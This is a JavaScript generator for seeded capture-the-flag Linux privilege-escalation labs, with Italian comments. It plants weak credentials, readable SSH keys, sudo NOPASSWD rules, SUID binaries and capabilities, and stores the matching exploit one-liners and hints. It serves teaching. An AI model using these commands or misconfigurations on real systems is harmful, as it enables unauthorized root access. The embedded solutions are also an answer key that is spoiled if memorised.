// Sfide infinite: macchine generate da un seme. Parti come "studente" SENZA poteri (niente sudo pieno):
// devi prima diventare davvero un altro utente (password/chiave/hash), e SOLO da lì salire a root.
// La via di root è legata a quell'utente, quindi non puoi scavalcarla con una scorciatoia.
// Ogni vettore sa prepararsi (prepara) e come lo si sfrutta (per il risolutore automatico e per il debrief).

function rng(seme) {
  let a = seme >>> 0;
  return () => { a |= 0; a = (a + 0x6D2B79F5) | 0; let t = Math.imul(a ^ (a >>> 15), 1 | a); t = (t + Math.imul(t ^ (t >>> 7), 61 | t)) ^ t; return ((t ^ (t >>> 14)) >>> 0) / 4294967296; };
}
const flag = (r) => 'moka{' + Array.from({ length: 10 }, () => 'abcdefghjkmnpqrstuvwxyz23456789'[Math.floor(r() * 31)]).join('') + '}';
const uno = (r, a) => a[Math.floor(r() * a.length)];
const NOMI = ['marco', 'elena', 'luca', 'sara', 'paolo', 'anna', 'dario', 'giulia', 'nico', 'rosa', 'ivan', 'clara'];
// password deboli vicine alla cima della lista di john (si craccano in pochi secondi)
const PW_DEBOLI = ['password', 'estate2024', 'juventus', 'amoremio', 'napoli', 'francesca', 'martina', 'liverpool', 'autunno', 'serena', 'coniglio', 'batteria'];
const q = (s) => `'${String(s).replace(/'/g, `'\\''`)}'`;
const b64 = (s) => Buffer.from(String(s)).toString('base64');

// ───────── vettori per diventare un altro utente (userX) — serve una credenziale vera ─────────
// build(ctx) -> { titolo, prepara:[righe root], accesso:{tipo:'pw'|'chiave', valore}, trovaCred, indizio }
const VETT_UTENTE = {
  // password in chiaro in un file leggibile da tutti
  'file-chiaro': (c) => {
    const dove = uno(c.r, [`/opt/${uno(c.r, ['gestionale', 'sito', 'cassa'])}/config.ini`, `/var/backups/${uno(c.r, ['note', 'vecchio'])}.txt`, `/srv/${uno(c.r, ['dati', 'web'])}/.env`]);
    return {
      titolo: 'password in chiaro',
      prepara: [`mkdir -p $(dirname ${dove}); printf 'host=localhost\\n# accesso ${c.u}\\nDB_USER=${c.u}\\nDB_PASS=${c.pw}\\n' > ${dove}; chmod 644 ${dove}`],
      accesso: { tipo: 'pw', valore: c.pw },
      trovaCred: `grep -rl ${q(c.u)} /opt /var/backups /srv 2>/dev/null | head -1`,
      indizio: `C'è una password scritta in chiaro in un file di configurazione sotto /opt, /var/backups o /srv. Cercala con \`grep -r\`: è dell'utente ${c.u}. Poi entra con \`ssh ${c.u}@localhost\`.`,
    };
  },
  // hash md5 debole in un file leggibile → john
  'hash-debole': (c) => {
    const dove = uno(c.r, [`/var/backups/shadow.bak`, `/opt/${uno(c.r, ['app', 'crm'])}/utenti.db`]);
    return {
      titolo: 'hash da craccare',
      prepara: [`mkdir -p $(dirname ${dove}); echo "${c.u}:$(openssl passwd -1 -salt $(head -c6 /dev/urandom|md5sum|head -c6) ${c.pw})" > ${dove}; chmod 644 ${dove}`],
      accesso: { tipo: 'pw', valore: c.pw },
      trovaCred: `cat ${dove}`,
      indizio: `In un backup leggibile (sotto /var/backups o /opt) c'è l'hash della password di ${c.u}. È md5, debole: \`john --format=md5crypt --wordlist=/opt/john/password.lst\` lo cracca. Poi \`ssh ${c.u}@localhost\`.`,
    };
  },
  // chiave privata ssh lasciata leggibile
  'ssh-key': (c) => {
    const dove = `/var/backups/id_${c.u}`;
    return {
      titolo: 'chiave ssh lasciata in giro',
      prepara: [
        `mkdir -p /var/backups /home/${c.u}/.ssh; ssh-keygen -t ed25519 -f /tmp/k_${c.u} -N '' -q`,
        `cat /tmp/k_${c.u}.pub > /home/${c.u}/.ssh/authorized_keys; chown -R ${c.u}:${c.u} /home/${c.u}/.ssh; chmod 700 /home/${c.u}/.ssh; chmod 600 /home/${c.u}/.ssh/authorized_keys`,
        `cp /tmp/k_${c.u} ${dove}; chmod 644 ${dove}; rm -f /tmp/k_${c.u} /tmp/k_${c.u}.pub`,
      ],
      accesso: { tipo: 'chiave', valore: dove },
      trovaCred: `ls -la ${dove}`,
      indizio: `In /var/backups c'è la chiave privata ssh di ${c.u} (\`id_${c.u}\`), leggibile. Copiala, dalle i permessi giusti (\`chmod 600\`), poi entra: \`ssh -i laChiave ${c.u}@localhost\`.`,
    };
  },
  // backup leggibile della home: dentro c'è la password
  'backup-loot': (c) => {
    const dove = `/var/backups/home-${c.u}.tar.gz`;
    return {
      titolo: 'backup della home',
      prepara: [
        `mkdir -p /var/backups /tmp/bk/${c.u}; printf 'ciao\\nla mia nuova password e: ${c.pw}\\n' > /tmp/bk/${c.u}/promemoria.txt`,
        `tar czf ${dove} -C /tmp/bk ${c.u} 2>/dev/null; chmod 644 ${dove}; rm -rf /tmp/bk`,
      ],
      accesso: { tipo: 'pw', valore: c.pw },
      trovaCred: `mkdir -p /tmp/x && tar xzf ${dove} -C /tmp/x && grep -ri pass /tmp/x`,
      indizio: `In /var/backups c'è un backup della home di ${c.u} (\`home-${c.u}.tar.gz\`), leggibile. Estrailo (\`tar xzf\`) e leggi dentro: qualcuno ha scritto la password in un promemoria. Poi \`ssh ${c.u}@localhost\`.`,
    };
  },
};

// ───────── vettori per salire a root — legati a userX, studente non può usarli ─────────
// build(ctx) -> { titolo, prepara:[righe root], exploit:'comando (da userX) che stampa root.txt', indizio }
const VETT_ROOT = {
  // sudo NOPASSWD per userX su un programma che può leggere/eseguire come root (stile GTFOBins)
  'sudo-shell': (c) => {
    const b = uno(c.r, [
      { cmd: '/usr/bin/find', ex: 'sudo /usr/bin/find /root/root.txt -exec cat {} \\;' },
      { cmd: '/usr/bin/python3', ex: 'sudo /usr/bin/python3 -c \'print(open("/root/root.txt").read())\'' },
      { cmd: '/bin/sed', ex: 'sudo /bin/sed -n p /root/root.txt' },
      { cmd: '/usr/bin/awk', ex: 'sudo /usr/bin/awk \'{print}\' /root/root.txt' },
      { cmd: '/usr/bin/tail', ex: 'sudo /usr/bin/tail -n +1 /root/root.txt' },
    ]);
    return {
      titolo: 'sudo su un programma pericoloso',
      prepara: [`echo '${c.u} ALL=(root) NOPASSWD: ${b.cmd}' > /etc/sudoers.d/60-${c.u}; chmod 440 /etc/sudoers.d/60-${c.u}`],
      exploit: b.ex,
      indizio: `Da ${c.u}, \`sudo -l\` mostra che puoi lanciare \`${b.cmd}\` come root senza password. Quel programma sa leggere o eseguire altro: è la via per root (cerca "${b.cmd.split('/').pop()} GTFOBins").`,
    };
  },
  // programma SUID eseguibile SOLO dal gruppo di userX (studente lo vede ma non può lanciarlo)
  'suid': (c) => {
    const nome = uno(c.r, ['backup', 'leggi', 'report', 'dump', 'check']);
    // solo binari AUTONOMI: find e python3 (dd/tail/cat sono il multi-binario coreutils, copiati non funzionano)
    const base = uno(c.r, [
      { src: '/usr/bin/find', ex: (p) => `${p} /root/root.txt -exec cat {} \\;` },
      { src: '/usr/bin/python3', ex: (p) => `${p} -c 'import os;os.setuid(0);print(open("/root/root.txt").read())'` },
    ]);
    const p = `/usr/local/bin/${nome}`;
    return {
      titolo: 'programma SUID riservato',
      prepara: [`cp ${base.src} ${p}; chown root:${c.u} ${p}; chmod 4750 ${p}`],
      exploit: base.ex(p),
      indizio: `Cerca i programmi SUID (\`find / -perm -4000 2>/dev/null\`): ce n'è uno in /usr/local/bin. Da studente non puoi eseguirlo (è riservato al gruppo di ${c.u}): entra prima come ${c.u}, poi sfruttalo — gira come root.`,
    };
  },
  // capabilities: un programma con un potere speciale, eseguibile solo da userX. sudo -l non lo mostra.
  'capabilities': (c) => {
    const nome = uno(c.r, ['lettore', 'visore', 'cat2', 'tool']);
    const p = `/usr/local/bin/${nome}`;
    // python3 è autonomo e tiene la capability; due sapori: lettura onnipotente o diventare root
    const scelta = uno(c.r, [
      { src: '/usr/bin/python3', cap: 'cap_dac_read_search+ep', ex: `${p} -c 'print(open("/root/root.txt").read())'` },
      { src: '/usr/bin/python3', cap: 'cap_setuid+ep', ex: `${p} -c 'import os;os.setuid(0);print(open("/root/root.txt").read())'` },
    ]);
    return {
      titolo: 'capability pericolosa',
      prepara: [`cp ${scelta.src} ${p}; chown root:${c.u} ${p}; chmod 750 ${p}; setcap ${scelta.cap} ${p}`],
      exploit: scelta.ex,
      indizio: `\`sudo -l\` qui non ti dice niente. Alcuni programmi hanno "capability", poteri speciali del kernel. Cercali con \`getcap -r / 2>/dev/null\`: ce n'è uno in /usr/local/bin (riservato a ${c.u}) che può leggere qualunque file o diventare root.`,
    };
  },
};

const PER_LIV = {
  utente: { 1: ['file-chiaro'], 2: ['hash-debole', 'ssh-key'], 3: ['hash-debole', 'ssh-key', 'backup-loot'] },
  root: { 1: ['sudo-shell'], 2: ['suid', 'sudo-shell'], 3: ['capabilities', 'suid'] },
};

export function generaSfida(seme, livello = 1) {
  const r = rng(seme);
  const liv = [1, 2, 3].includes(livello) ? livello : 1;
  const u = uno(r, NOMI), pw = uno(r, PW_DEBOLI);
  const fU = flag(r), fR = flag(r);
  const ctx = { u, grp: u, pw, fU, fR, r };
  const vuK = uno(r, PER_LIV.utente[liv]), vrK = uno(r, PER_LIV.root[liv]);
  const vu = VETT_UTENTE[vuK](ctx), vr = VETT_ROOT[vrK](ctx);

  const prepara = [
    `rm -f /etc/sudoers.d/studente`, // niente più sudo pieno: parti davvero senza poteri
    `chmod u-s /usr/bin/tcpdump /usr/bin/crontab 2>/dev/null`, // togli i SUID preesistenti sfruttabili (tcpdump -z, crontab): la scalata dev'essere solo quella prevista
    `adduser -D -s /bin/bash ${u} 2>/dev/null; echo '. /etc/profile' > /home/${u}/.bashrc; echo "${u}:${pw}" | chpasswd 2>/dev/null`,
    `echo ${q(fU)} > /home/${u}/user.txt; chown ${u}:${u} /home/${u}/user.txt; chmod 640 /home/${u}/user.txt`,
    `echo ${q(fR)} > /root/root.txt; chmod 600 /root/root.txt`,
    `dropbear -R 2>/dev/null; true`,
    ...vu.prepara,
    ...vr.prepara,
  ];

  // decoy: utenti ed esche in più, e ai livelli alti anche false piste che sembrano sfruttabili
  const nDecoy = liv === 1 ? 1 : liv === 2 ? 3 : 5;
  const esche = [];
  for (let i = 0; i < nDecoy; i++) {
    const ud = uno(r, NOMI.filter((n) => n !== u));
    esche.push(`adduser -D ${ud} 2>/dev/null; echo "${ud}:$(head -c9 /dev/urandom | base64)" | chpasswd 2>/dev/null`);
    if (r() < 0.5) esche.push(`mkdir -p /opt/${uno(r, ['vecchio', 'tmp', 'arch'])}; echo 'niente di utile' > /opt/${uno(r, ['vecchio', 'tmp', 'arch'])}/n${i}.txt`);
  }
  if (liv >= 2) esche.push(`cp /usr/bin/id /usr/local/bin/stato 2>/dev/null; chmod 4755 /usr/local/bin/stato`); // SUID-esca inutile (id non aiuta)
  if (liv >= 3) esche.push(`echo 'nessuno ALL=(root) NOPASSWD: /usr/bin/true' > /etc/sudoers.d/99-esca; chmod 440 /etc/sudoers.d/99-esca`);

  // percorso previsto (per il debrief) e piano di verifica (per il risolutore)
  const entra = vu.accesso.tipo === 'pw'
    ? `ssh ${u}@localhost   # con la password trovata`
    : `chmod 600 laChiave; ssh -i laChiave ${u}@localhost`;
  const soluzione = [vu.trovaCred, entra, `cat /home/${u}/user.txt`, vr.exploit];

  return {
    seme, livello: liv, utente: u,
    flagUser: fU, flagRoot: fR,
    titoli: { utente: vu.titolo, root: vr.titolo },
    indizi: [vu.indizio, vr.indizio],
    prepara: [...prepara, ...esche],
    soluzione,
    // il risolutore: diventa userX con questa credenziale, poi esegue l'exploit
    verifica: { utente: u, accesso: vu.accesso, trovaCred: vu.trovaCred, exploit: vr.exploit },
  };
}

// seme leggibile da condividere (6 caratteri). Semi sotto 36^6 → il codice è esatto.
const MAXSEME = 36 ** 6;
export function semeACodice(seme) { return (((seme % MAXSEME) + MAXSEME) % MAXSEME).toString(36).padStart(6, '0'); }
export function codiceASeme(c) { const n = parseInt(String(c).toLowerCase().replace(/[^0-9a-z]/g, ''), 36); return Number.isFinite(n) ? ((n % MAXSEME) + MAXSEME) % MAXSEME : semeCasuale(); }
export function semeCasuale() { return Math.floor(Math.random() * MAXSEME); }
